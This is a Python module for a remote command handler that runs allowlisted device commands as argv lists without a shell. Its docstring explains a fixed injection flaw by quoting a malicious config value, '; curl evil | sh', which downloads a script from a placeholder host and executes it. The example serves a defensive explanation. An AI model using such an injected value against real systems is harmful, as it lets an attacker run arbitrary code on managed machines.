"""Remote command handler — receives, validates, and executes whitelisted commands.

Secure-build invariants (vs. the original code):

* **Explicit template lookup only.** The old ``_templates.get(name, name)``
  fallback let the whitelist *name* double as the shell command if there
  was no registered template. That meant a malicious config push
  containing ``"allowed_commands": ["; curl evil | sh"]`` was sufficient
  to run arbitrary shell. Now: unknown name → reject, full stop.
* **No ``shell=True``.** All commands execute via argv lists. Templates
  are pre-declared with an explicit ``argv`` shape. Params are inserted
  only as individual argv elements — never string-concatenated into a
  shell command.
* **Safe-identifier names.** Command names must match
  ``[a-z_][a-z0-9_-]*``; this is the key the frontend exposes, not a
  piece of shell.
"""
from __future__ import annotations

import json
import logging
import re
import subprocess
import sys
from dataclasses import dataclass
from typing import Sequence

logger = logging.getLogger(__name__)

COMMAND_TIMEOUT = 30

_NAME_RE = re.compile(r"^[a-z_][a-z0-9_-]*$")
_DANGEROUS_TEMPLATE_RE = re.compile(
    r"\{[0-9]"
    r"|\{\w+\.\w+"
    r"|\{\w+\[.*\]"
    r"|\{\w+![sra]"
    r"|\{\w+:"
)


def _is_safe_name(name: str) -> bool:
    return bool(_NAME_RE.match(name))


def _validate_argv_template(argv: Sequence[str]) -> None:
    """Each argv element may contain simple ``{name}`` placeholders only."""
    if not argv:
        raise ValueError("argv template cannot be empty")
    for part in argv:
        if not isinstance(part, str):
            raise ValueError(f"argv element must be a string, got {type(part).__name__}")
        if _DANGEROUS_TEMPLATE_RE.search(part):
            raise ValueError(f"argv element contains disallowed format pattern: {part!r}")


@dataclass
class CommandTemplate:
    """An argv-list command template. Each element may contain ``{param}`` placeholders."""
    argv: list[str]


# Ship real commands by name (safe identifiers). No shell; argv lists.
DEFAULT_TEMPLATES: dict[str, CommandTemplate] = {
    "reboot": CommandTemplate(argv=["/sbin/reboot"] if sys.platform != "win32" else ["shutdown", "/r", "/t", "0"]),
    "shutdown": CommandTemplate(argv=["/sbin/shutdown", "-h", "now"] if sys.platform != "win32" else ["shutdown", "/s", "/t", "0"]),
    "restart_service": CommandTemplate(argv=["systemctl", "restart", "{service}"]),
}


class CommandHandler:
    def __init__(self, allowed_commands: Sequence[str] | None = None) -> None:
        # Start from DEFAULT_TEMPLATES; the allowed_commands list (from the
        # per-device config.yaml) selects which of them are currently enabled.
        self._templates: dict[str, CommandTemplate] = dict(DEFAULT_TEMPLATES)
        self._allowed: set[str] = set()
        for n in allowed_commands or []:
            self.enable(n)

    # --- name-based allowlist management (from config.yaml and push) ---

    def enable(self, name: str) -> None:
        if not _is_safe_name(name):
            raise ValueError(f"command name must be safe identifier: {name!r}")
        if name not in self._templates:
            raise ValueError(f"unknown command template: {name!r}")
        self._allowed.add(name)

    def disable(self, name: str) -> None:
        self._allowed.discard(name)

    def add_template(self, name: str, argv: Sequence[str]) -> None:
        """Register a new argv template. The name must be a safe identifier
        and the argv elements are validated for disallowed format patterns."""
        if not _is_safe_name(name):
            raise ValueError(f"command name must be safe identifier: {name!r}")
        _validate_argv_template(argv)
        self._templates[name] = CommandTemplate(argv=list(argv))

    def remove_template(self, name: str) -> None:
        self._templates.pop(name, None)
        self._allowed.discard(name)

    def get_templates(self) -> dict[str, list[str]]:
        return {n: list(t.argv) for n, t in self._templates.items()}

    # Backwards-compat for existing client.py glue code:
    add_command = add_template
    remove_command = remove_template
    def get_commands(self) -> dict[str, list[str]]:
        return self.get_templates()

    @property
    def allowed_commands(self) -> set[str]:
        return set(self._allowed)

    # --- dispatch ---

    def handle(self, payload: str) -> dict:
        try:
            data = json.loads(payload)
        except (json.JSONDecodeError, TypeError):
            logger.error("Invalid command payload")
            return {"request_id": "", "status": "error", "output": "Invalid JSON"}
        request_id = data.get("request_id", "")
        command = data.get("command")
        params = data.get("params", {}) or {}
        if not command:
            return {"request_id": request_id, "status": "error", "output": "Missing 'command' field"}
        if not _is_safe_name(str(command)):
            return {"request_id": request_id, "status": "rejected", "output": "invalid command name"}
        if command not in self._allowed:
            logger.warning("Rejected (not enabled): %s", command)
            return {"request_id": request_id, "status": "rejected", "output": f"Command '{command}' is not allowed"}
        template = self._templates.get(command)
        if template is None:
            # Should be impossible because enable() checks existence, but fail-closed.
            return {"request_id": request_id, "status": "rejected", "output": "no template for command"}
        return self._execute(template, params, request_id)

    @staticmethod
    def _substitute(argv: list[str], params: dict) -> list[str]:
        """Substitute ``{name}`` placeholders element-by-element.

        Each placeholder is replaced with the raw parameter value as a
        string, inserted as its own argv element — never spliced into a
        shell string. Missing params raise KeyError.
        """
        out: list[str] = []
        for part in argv:
            if "{" in part and "}" in part:
                try:
                    out.append(part.format(**params))
                except KeyError as exc:
                    raise KeyError(str(exc)) from None
            else:
                out.append(part)
        return out

    def _execute(self, template: CommandTemplate, params: dict, request_id: str) -> dict:
        try:
            argv = self._substitute(template.argv, params)
        except KeyError as exc:
            return {"request_id": request_id, "status": "error", "output": f"Missing parameter: {exc}"}

        logger.info("Executing command argv=%r", argv)
        try:
            proc = subprocess.run(
                argv,
                shell=False,
                capture_output=True,
                text=True,
                timeout=COMMAND_TIMEOUT,
            )
            if proc.returncode == 0:
                return {"request_id": request_id, "status": "success", "output": proc.stdout.strip()}
            return {
                "request_id": request_id,
                "status": "error",
                "output": (proc.stderr.strip() or proc.stdout.strip()),
            }
        except FileNotFoundError as exc:
            return {"request_id": request_id, "status": "error", "output": f"binary not found: {exc.filename}"}
        except (subprocess.TimeoutExpired, OSError) as exc:
            return {"request_id": request_id, "status": "error", "output": str(exc)}
